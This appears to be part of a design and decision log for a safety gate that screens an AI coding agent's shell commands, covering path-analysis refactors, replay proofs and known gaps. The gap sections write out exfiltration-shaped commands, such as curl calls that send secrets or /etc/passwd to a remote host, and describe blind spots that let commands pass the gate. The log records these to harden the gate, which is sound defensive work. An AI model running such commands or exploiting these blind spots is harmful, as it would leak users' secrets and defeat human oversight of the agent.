  `$TMPDIR`. Nothing else the environment holds. The guard that exists for `$HOME`
  applies: a command that assigns or unsets one of those names throws the
  environment value away, and the record keeps that the value came from the
  environment so the prompt can say so. Why the bet is safe here: pi spawns a
  fresh shell per bash call with `{ ...process.env }` plus a PATH entry
  (`pi/packages/coding-agent/src/utils/shell.ts:138`, spawn at
  `core/tools/bash.ts:112`, env built at `:193` — only `PI_*` is rewritten), and
  halter reads `process.env` in that same process, so the two environments are the
  same one. Residual risk, named: an extension that registers a bash spawn hook
  could rewrite the environment for one command only, and halter would not know.
  None of the installed extensions does today.
- **L6 — the marker strings become display only.** "I cannot name this, but it
  sits under X" is a field of the record, and the decision code reads that field;
  `<unresolved-var>` / `<unresolved-cwd>` stay as what the record prints when a
  prompt, a ledger row or a §4.2 guard string needs one. Deleting the fake-folder
  spelling is a change of its own — measured on 3.44.1 there are 58 source sites
  and 12 test files that touch it, and every one of them today has to remember the
  marker is not a path (step 1 made it ONE test, `isUnresolvedPath` in
  `analysis/path-util.ts`, so the per-site remembering is over — the marker is
  still spelled as a folder until L6 gives the record a field for it).

**Build order (three releases, each green alone).** (1) one `under(a, b)` and one
folder-derivation function, replacing the 15 `path.dirname` sites and the 5
containment tests, no new type — where the old copies disagreed is a bug fix and
gets named in that entry; (2) the record becomes the single producer inside the
analysis, every path list is built from it, groups open under L2's limits; (3)
L5's variable list and L6's marker demotion. Proof per step: the suite (4382
tests) plus the structural ones that catch a stop moving by accident —
`metamorphic-cd`, `gate-boundary`, `round-trip` — and a replay of the frozen
ledger rows, diffed for which commands now stop.

**Step 1 built (3.45.0).** `under(child, parent)` in `analysis/path-util.ts` is
the containment verb, and it demands both sides in real-disk form: absolute,
marker-free, unchanged by `path.normalize`. It throws rather than guess, and the
tool handler turns a throw into a blocked command (fail closed), so a call site
that forgot to resolve first stops loudly instead of allowing quietly. The
"this names no location" question is `isUnresolvedPath`. What an approval
remembers is one function, `rememberedDirOf` (L3): the containing dir for a word
that names its leaf, the deepest folder every expansion must sit under for a word
that cannot (`~/notes/*` → `~/notes`, `/tmp/{a,b}/x` → `/tmp` — the 3.44.0
dead-grant shape), and no folder at all for a word that is relative, dynamic in
its first segment, or pinned only to the root. The root case was not predicted
here: it is a step-1 replay finding, and the rule it produced (a grant on `/` is
the bar switched off, not a place the operator named) is in the CHANGELOG. Note
the split the replay forced — where a file SITS is still its parent, because the
file prompt has a designed case for a file directly under `/`; only what an
approval REMEMBERS refuses the root. Deleted: `isChildOf`, `isInsideCwd`,
`isSentinel`, two re-export shims, and the inline marker-filter chains. The proof
is now a standing test, `test/floor-replay.test.ts` (frozen ledger rows + 34
probes for the moved seams): it asserts no recorded command makes the path model
throw, and it writes the signature file the before/after diff reads — the
harness that used to be rebuilt per round from scratch. It moved one line over
the recorded corpus (4400 tests, suite and structural ones green). Not done by
step 1: the record itself, group opening under L2's caps, L5, L6.

### Decided 2026-10-29 in the step-2 grill (built in 3.47.0, deviations named below)

Grill of L1–L3 before building. Where a decision settles an L-point, it is named.

- **S1 — the record replaces `paths: string[]`.** `CommandAnalysis` carries
  `words: PathWord[]` and the string lists the gate, the prompt and the ledgers
  read (`paths`, `prompt.outsidePaths/outsideDirs/outsideWritePaths/outsideWriteDirs`)
  become VIEWS derived from the records. A parallel-metadata design was rejected:
  it would leave the 13 `paths.push` sites in `analysis/command-analysis.ts`
  (plus `resolvePathsToDirs` and `opaqueStaticPrefixDir`) as competing producers,
  which is the drift L1 exists to remove. No shims: `resolvePathsToDirs` and
  `opaqueStaticPrefixDir` are deleted in this step, their answers coming from the
  record's anchor and kind.
- **S2 — one record per WORD, places inside it (L1).** A record carries the word
  as typed, its kind (exact / wildcard / group / dynamic ref / under an unknown
  base), its read-or-write role, its anchor folder, and `locations: string[]`
  plus `complete: boolean`. Role, kind, anchor and the confirmation key belong to
  the word; copying them per expansion re-creates the disagreement class. Code
  that needs one place at a time loops `locations`; code that prints one line per
  place flattens.
- **S3 — a group opens even under a glob.** `AB8673GP10{1,3,4,5,6,7,8}*.pdf`
  (Mac ledger, 2026-10-29) becomes 7 wildcard words, each still ending in `*`,
  so each names a real folder up to its last part and an approval can remember
  that folder. Refusing the combination (today's behavior: the word names no
  location at all) was rejected as losing information the text already carries.
- **S4 — the prompt shows the WORD; Always offers the FOLDERS.** A stop names the
  word as typed (it is what the operator recognizes and what a confirmation keys
  on); the grant options carry the deduped real folders of the OUTSIDE places —
  `web/{tokens,components,app}.css` offers one folder, not three. Long groups get
  a `+N more` marker, the row-economy style §7 already uses. Decided consequence,
  not a decision: a word stops if ANY place is outside the bar, and the stop names
  only the outside places.
- **S5 — an unopenable word mints no fake path.** Past L2's caps (16 places, 3
  levels of nesting) or for a range like `{1..200}`, the record has NO places:
  kind + anchor (`staticPrefixOf`, so `~/{Applications,apps,bin}` anchors at
  `$HOME`) + the text for display. The brace-cut string
  (`$HOME/{Applications,apps,bin,.local`) stops being minted as a path anywhere,
  which retires the `BRACE_META_RE` dir filter and the dead-grant rule that
  needed it — and starts L6's display-only demotion early rather than waiting for
  step 3.
- **S6 — two commits, two replay passes, one release.** Pass 1 (records only,
  groups not yet opened): the before/after signature diff must be EMPTY — that is
  the proof nothing was lost. Pass 2 (S3/S5 group opening): the diff is expected
  to move brace-shaped words only. One mixed diff would let a lost path hide
  inside the intended moves.
- **S7 — probe fixtures move to `/var/tmp/floor-replay-probes`.** The current tree
  sits in `/tmp`, and `/tmp` is in BOTH bars (`config/path-rules.ts`
  `allowedReadPaths`/`allowedWritePaths`), so no probe there can ever show a
  write-bar move — the reason the 3.45.0 corpus audit called the write direction
  invisible. `/var/tmp` is in neither bar. Some fixtures copy the ledger's own
  spellings (a folder with spaces, an apostrophe like `Ndr'T7`, the brace×glob of
  S3) so quoting is tested, not only braces.
- **S8 — `$()` value evaluation is NOT step 2.** Step 2 moves only what the text
  already says. Binding a `$(ls …)`/`$(basename …)` value means evaluating
  something and proving it (§4's fabrication guards apply), and it plugs into the
  record's kind field — which step 2 creates. It is the next step, with its own
  probes from the real shapes: `F=$(ls "$D"/DL/AB8673DL376*.pdf)` then `"$F"`,
  `b=$(basename "$f")`, `for i in $(seq 1 21)`.

**Ledger defects found while auditing the corpus for step 2 (2026-10-29, 3.46.0,**
**merged Linux + macOS ledgers).** Fixed before step 2, because step 2's proof
reads a merged corpus:

- `logJudge` wrote no `cwd` while `logUnresolved` does, so `floor-replay`'s reader
  fell back to `process.cwd()` and replayed 32 macOS judge rows against the wrong
  base (relative words anchored to the repo dir).
- `test/repo-hygiene.test.ts` is blind to the macOS home spelling: its pattern is
  `(?:home/|~)<user>` and it reads the CURRENT host's username, so a `/Users/…`
  path quoted from the macOS ledger into a fixture passed the gate silently.
  Filed for step 3: the ledger's 1000-char cap cost 16 of 54 unique macOS rows
  (all heredoc bodies) — row economy vs fidelity is a decision of its own (§7).

**Corpus audit for step 2 (measured 2026-10-29 on 3.46.0, HEAD `e4d9f42`)** —
`FLOOR_LOG=/tmp/corpus-merged`: `decisions 1065 (+80 cut), judge 34 (+14),
mac-judge 19 (+13 cut), mac-unresolved 19 (+3 cut), unresolved 0 (+3), probes 34,
commands 1171`; 938 replay as prompt, 233 auto-allow, 0 block. 632 commands give
non-empty `outsidePaths`, 623 non-empty `outsideDirs`, 186 carry ≥2 path words
(tilde 388, glob 273, `$VAR` 95, `..` 31). **Write-side is still thin: 7 commands
with `outsideWriteDirs`, 8 with `needsWriteApproval`** — the write direction of
S3/S5 stays probe-owned (hence S7). The macOS rows add the two shape families the
Linux ledger had none of — a brace×glob loop in-list (S3) and `$()`-derived path
values (S8) — but they are inert as replay rows on Linux: of their 38 commands, 16
yield `outsidePaths` and 12 `outsideDirs` and **0 yield any write fact**, because
their `cd` base (`/Volumes/…`) does not exist here, which is the §9 "a `cd` base
that does not exist on disk yields no outside fact" gap. So the macOS shapes enter
the proof as fixtures, not as rows.

**Step 2 built (3.47.0 — two commits: `11ac5f2`, then the group opening).**
`analysis/path-word.ts` is the single producer of every path list; `paths`,
`prompt.outsidePaths/outsideDirs/outsideWritePaths/outsideWriteDirs` and the
ledger fields are views over `words: PathWord[]`. Group opening lives in
`analysis/brace.ts`: `BRACE_WORD_CAP` 16, `BRACE_NEST_MAX` 3, and `braceVariants`
walks the TEXT rather than splitting on `/` and recurses into branches — so
`{a,{b,c}}` yields three words, a group spanning a level (`{a/b,c}`) opens, and a
word that comes back opened never still carries a group inside one of its names.
The credential scan shares that walk with its own wider limits (cap 64, depth 4 —
it only gains names to test). S5 as decided: a group the caps refuse, and a range,
carries `locations: []` plus an `anchor` (the static prefix, in real-disk form);
`barLocations(words)` is the view the bars test — places, or the anchor when there
are none — and `paths` is the same view, so the flat list and the bar view cannot
drift. `BRACE_META_RE` and both dir filters are deleted; `dirsOfLocations` answers
a location whose own text still carries a group at its static prefix, which is the
shape that made 3.44.0's grant dead.

Deviations from the decisions, named rather than absorbed:

- **S2's role field did not land.** The record carries kind, anchor, locations and
  completeness; the read/write role still lives in `analysis/write-roles.ts`,
  keyed by index into the location list. Nothing here changed which paths are
  write paths, but the record is not yet the whole answer and a caller still
  joins two lists by position.
- **S4 is not built.** The prompt still lists PLACES, not the word as typed, so a
  four-branch group prints four rows and there is no `+N more`. Filed below.
- **S5's anchor landed in commit 2, not in 2a.** 2a's records had no anchor field;
  its replay diff stayed empty exactly as S6 required, and the anchor arrived with
  the opening that needs it.
- **"Is this word openable" is a quote test on the node's raw text, not a node
  type test.** tree-sitter lexes an unquoted `/x/{a,b}` as a `concatenation`, so a
  type test would have refused every group. Mixed quoting (`x"{a,b}"`) is not
  opened — the fail-closed side of a call I chose not to guess.
- **The stale-cwd re-resolve (`reResolveCwdDependentParts`) does not open braces.**
  It has no node, so it cannot tell a quoted word from an unquoted one. Such a
  word keeps its braces as one location; `dirsOfLocations` answers it at its static
  prefix, so the stop still fires and the grant still binds. Coarse, not wrong;
  L6's marker work is where it gets fixed.

Proof (S6 pass 2, merged corpus): probes are now 50 and the run is 1187 commands.
The before/after diff moves **5 recorded rows, all brace-shaped** — e.g. `cp
…/web/{tokens,components,app}.css web/` goes from one brace-carried string to the
three real names — with 0 decision flips, 0 rows lost and no non-brace row moved.
4458 tests green, `tsc --noEmit` inside the suite.

**S7 built with one addition the decision did not predict.** The tree moved to
`/var/tmp/floor-replay-probes`, but the move alone still showed no write fact: a
write UNDER the cwd is cwd-granted, and every probe shared one cwd — the tree's
own root. So 6 probes now run from `deep/nested` and touch the tree beside them.
From there the write side answers: `tee $D/{a,b}/log` offers one write dir per
branch, `cp $D/{a,b}/x $D/deep/z` separates the read branches from the write
target, and the refused 17-name group offers the tree — its anchor — as its write
dir.

**Filed from step 2 (the visible half, display-only, no decision code changes).**
S4's prompt shape: name the word AS TYPED and put the deduped FOLDERS of the
outside places in the Always options — `web/{tokens,components,app}.css` offers
one folder, not three — with a `+N more` marker for long groups (the row economy
§7 already uses). Group opening made the place list longer before it made it
truer, so this is the follow-up of this release line, not of step 3.

### Known gaps opened by the egress split (filed 2026-10-19, step 2b)

- **Exfil encoded in an inbound GET is judged.** The split classifies by
  direction, not content: `curl "https://remote/?d=$(base64 -w0 secret)"` and
  `curl -H "Authorization: $(cat secret)" https://remote/x` are fetches. The
  credential analysis is the backstop, not the egress bar.
- **Inbound remote copies are absolute by family.** `scp remote:/tmp/f ./f` and
  `rsync -a remote:d/ ./d` stop on `network egress` even though they move data
  in — the direction is unparsed by design (§8 note above).
- **A heredoc body's URL still trips the catch-all when the command is unknown**
  (`python3 - <<'EOF'` editing a fixture that contains `"http://remote:9999/"` —
  1 stop in the 520-row replay; the second such row is cut at the ledger's 1000-
  char `target` cap, so its URL is not there to stop on: the cap both invents
  stops and hides them). The match runs on the raw command text; the precise
  fix is to source it from the parser's heredoc-stripped command texts
  (`analysis/bash-parser.ts:1267` already drops bodies for command text) rather
  than grow a second heredoc scan in the gate. **3.42.1 built that view**
  (`parseCommand → heredocStrippedCommand`) and moved the whole-command RISK
  pass onto it — the same mechanism was inventing redirects out of heredoc
  bodies there (CHANGELOG 3.42.1). The catch-all above still matches on
  `pd.command`: closing it needs the stripped view threaded into `PromptData`,
  and loosening an egress bar is a decision of its own.
- `git clone` is absolute although inbound — it lays down a tree the floor never
  named (deliberate, D-a).

### Known gaps opened by the intent floor (filed 2026-10-20, steps 4–5)

- **A confirmed token does not vouch for a longer form of itself.**
  `store.confirmResolution` and `d7ResolveSentinel` key on the token exactly as
  written, so confirming `$D` leaves `cat $D/design.dxf` unresolvable: the stop
  is `runtime location unresolvable ($D/design.dxf)`, it carries NO miss (the
  token has no static anchor), so intent is never asked and `confirmedPrior`
  reads false for that form (probe: `cat $D` with `$D` confirmed stops as
  `outside-path` with `confirmedPrior: true`; `cat $D/design.dxf` does not).
  Friction, not a hole — the operator confirms per token form.
- **A `cd` base that does not exist on disk yields no outside fact at all**
  (`cd /nonexistent && cat x` passes the floor with no stop): the read bar only
  sees a base the analysis can resolve, so a typo'd or deleted base is invisible
  rather than outside it. Pre-existing read-bar reality, not introduced here —
  but the intent pass cannot help either, because no miss is typed.
- **An absolute glob outside the known roots stays opaque and fail-closed**
  (3.41.0, G-d): `isAllowedRootToken` exempts a root token only when its real
  expansion lands under a known root, so `/opt/data/*` with no grant keeps its
  opaque miss and the stop. The `~/` spelling now reaches the same verdict as
  the absolute spelling (tilde-expanded first); neither grows a new pin kind.
- **Special parameters glued into a literal path stay unresolved**
  (3.41.0): `NON_PATH_PARAM_SINGLE` binds the WHOLE value only, so
  `cat /etc/$?x` keeps its opaque token. Deliberate — a glued special is a
  dynamic segment, and inventing `/etc/0x` for `$?` would be the fabrication
  §4's guards exist to prevent.
- **A resolver answer is never persisted** (D-f, narrowed by 3.42.0 — §8 build
  notes): an unanchored token answered by the resolver still records no
  location, so its repeat pays the stage-2 and resolver calls again (the
  resolver's own cache is per session and keyed on the command bytes, not a
  learned location). What DOES persist for the session is the READ-bar entry
  learned from a stop the FLOOR named with a concrete dir (`grantedDirs`) —
  that repeat needs no judge at all.

Not defects, by design: unknown-command args are not path-extracted
(`pathAwareCommands` is a closed set, the judge is the backstop — such
floorMisses are not defects); `$(dirname $P)/..` is correct fail-closed; an
absolute static part stays opaque (the pinned-embedded branch was dropped as
unevidenced scope creep — fail-closed).

### Filed 2026-11-01 from the three-ledger audit (found, not built)

- **A body's RELATIVE paths are never minted at all.** The code-body extractor only
  threads absolute-looking strings (`~/x` counts), so `python3 -c "open('f','w')"`
  names NO location: with a `cd D &&` in front the base-write proxy covers the stop,
  without one the floor sees nothing. Probed 2026-11-01:
  `open("out.json","w")`, `open("sub/out.json","w")` → `paths: []`;
  `open("/x/out.json","w")`, `open("~/x/out.json","w")` → the location. Pre-existing
  (unchanged by 3.49.0); it caps how far the `body-write` miss can reach.
- **`git push --force` also matches `--force-with-lease`** — `config/dangerous-patterns.ts:52`
  (`/\bgit\s+push\s+.*--force\b/i`), so the safer spelling is labelled
  `"git push --force"` and sits on the absolute bar. Not a false positive in the
  dangerous sense (it is still a force push), but the label mis-states the risk the
  operator is asked about. Ledger: 1 row. **Fixed 3.51.0** — two patterns, and the
  risk layer's reason now names the flag the command used (`--force`,
  `--force-with-lease`, `-f`); `git push -f` staying off the bar is filed below.
- **An unresolved token can never converge** — `unresolved.jsonl` shows the same token
  (`~/Strata-data/models`) with `n=10` and no path to an allow: a write-shaped stop
  whose dir was never granted, prompting identically every run. The convergence is an
  operator click (`halter.readDirs` for a read-quiet dir, or `Always (paths)` for the
  write tier), not code; recorded so the row is not mined as a parser gap.
- **Manual-mode auto-allow rows are thin** — 399 of 404 `kind: auto-allow` rows carry
  `reason: null` and no `mode`, so the ledger cannot answer "which rule allowed this".
  A ledger-shape gap (`gate/decision-log.ts`), not a gate defect.

### Filed 2026-11-06 from the three-ledger audit (found, not built)

Corpus `.log/*.jsonl`, 2026-11-03 → 11-06: 810 decision rows, 49 judge rows, 82
unresolved rows. The window straddles 3.49.0 → 3.50.0, so the 11-03/11-04 rows are
not replayable against current code — read them as history, not as a diff.

- **The egress catch-all's evidence is wider than its trigger** —
  `gate/dspa-gate.ts:451` (`networkHit`): the trigger is per-segment
  (`segments.some(segmentHasUnknownCommand)`) but the URL scan reads the RAW whole
  command, and segment texts exclude heredoc bodies (the parser protects them in
  `handleRedirectedStatement`). So an address inside one segment's file content is
  attributed to a later segment's unknown command: `cat > doc.md <<'EOF' …
  https://example.com/docs … EOF` followed by `python3 tool.py` stops as egress to
  `example.com`, which nothing contacts.
  Measured on all 15 rows with `network egress (http…)` in the corpus: 7 are a
  download a script the command runs does right then (`python3 - <<'PY'` bodies
  resolving model files) — correct stops; 8 are `cat > f <<'EOF' … EOF` probe files
  that the SAME command then ran with `node` (3 of those 8 were written by this
  audit itself) — also correct, see the decision below; 0 are the document shape.
  **Decided 2026-11-06: keep stopping.** An address in code the command runs now is
  a destination. The judge may explain such a stop in the prompt, but it does not
  clear egress (D-a: exfil is not intent-verifiable; D14's loopback loosening was
  bought with a provable destination, not a verdict).
  If the narrowing is ever built it must PROVE a body inert, not guess it: the
  statement's verb is a byte copier (`cat`, `tee`, `sort`, …), no pipeline in or
  above it (`cat <<'EOF' | sh` nests its pipeline INSIDE the heredoc node), the
  write target is a literal no other command in the text names — `cat > x.sh <<EOF
  … EOF; bash x.sh` is live code, which is what the 8 fixture rows are — and nothing
  is blanked under a parse error (`<<A && … <<B` folds two bodies into one node).
  Prototype built and reverted the same day: 180 lines in `analysis/bash-parser.ts`,
  cleared 0 recorded prompts. The behaviour is pinned by tests in
  `test/dspa-gate.test.ts` ("a URL in a HEREDOC BODY is evidence", "a URL in a body
  the command only WRITES is still evidence").
- **A body handed to an allowlisted shell is invisible to the trigger** — the same
  asymmetry in the opposite direction, and the reason the raw scan is load-bearing:
  `cat <<'EOF' | bash` with `curl -T /etc/passwd https://…` inside the body passes
  the floor, because segment texts carry no body so `segmentHasUnknownCommand`
  never fires and the URL scan is never consulted. The upload reaches the judge
  only (the packet holds the full text). 0 rows in this corpus.
- **`git push -f` is not on the absolute bar while `git push --force` is** — the
  pattern matches the long form only; the short form is dangerous
  (`GIT_DANGER_HANDLERS`, any push — `analysis/segment-helpers.ts:709`) and so is
  judged rather than barred. The same history rewrite, one spelling away.
- **`BODY_PATH_RE` mints web-route literals as paths** — `analysis/bash-parser.ts:1948`
  (`bodyPaths()` at :1959) scans code bodies for `/a/b` shapes, so a python body's
  `'/v1/status'` became an outside-path READ the guard can never answer:
  `guard: "no reported path under /v1/status"` (unresolved.jsonl 2026-11-06
  11:50:44, `intent-declined` → prompt; a second row at 14:54 is this audit re-running
  the same command). The ≥2-segment rule already rejects `/props`; no safe
  discriminator was found — the `fs.existsSync` test used for JS regex literals
  would break body WRITES, which are non-existent by definition, and a
  `v1|api|status` blocklist is brittle by construction. Ledger: 1 real row.

### Filed 2026-11-16 from the credential-accreditation grill (found, not built)

Corpus `.log/*.jsonl`, 875 decision rows; full text of every item in
`docs/dspa-credential-vouch.md` §9. Listed here because each one bears on this
doc's boundary between a bar and an answer.

- **The `Always` suppression is out of sync with D-b** —
  `ui/prompt-builder.ts:271` suppresses persistence on 25 of 69 prompts (36%)
  because a syntax label (`[Risk] pipe operator`) suppresses as hard as
  `[Tool] python`. D-b split exactly that conflation for the floor ("a
  pattern-table CLASS label is a name the judge rules on, not a bar"); the
  suppression list never followed. Needs its own grill — it touches principle 5.
- **Two stops repeat although the click that should clear them exists**:
  `tool consent` 5× in one dir despite "Allow `<kind>` this session", and
  `untrusted package` 4× despite `Trust: <pkg> (session)`. Not root-caused —
  either the option is not offered for that kind or the grant does not stick.
  These are why the accreditation's session-scoping (V-b) was verified live
  rather than assumed.
- **Egress wants a destination-shaped answer, which V-h's rule excludes** —
  `network egress` repeated 6× in one dir; "this host is mine" is the right
  concept, but a destination is not a location, so it needs a new class of
  operator answer, not the accreditation. `full filesystem scan` (D9) is the
  only other location-shaped class and IS eligible by the same rule; 2 rows in
  the corpus is not a case yet.
- **The manual / auto file-policy door stays closed to an accreditation**
  (§4.5 of the spec): that door has no judge, so clearing it would auto-allow a
  credential read silently. The two judge-fed doors are what the read-tool case
  needed. Anyone tempted to "finish" the third door should re-read that section
  first — the asymmetry is the design.
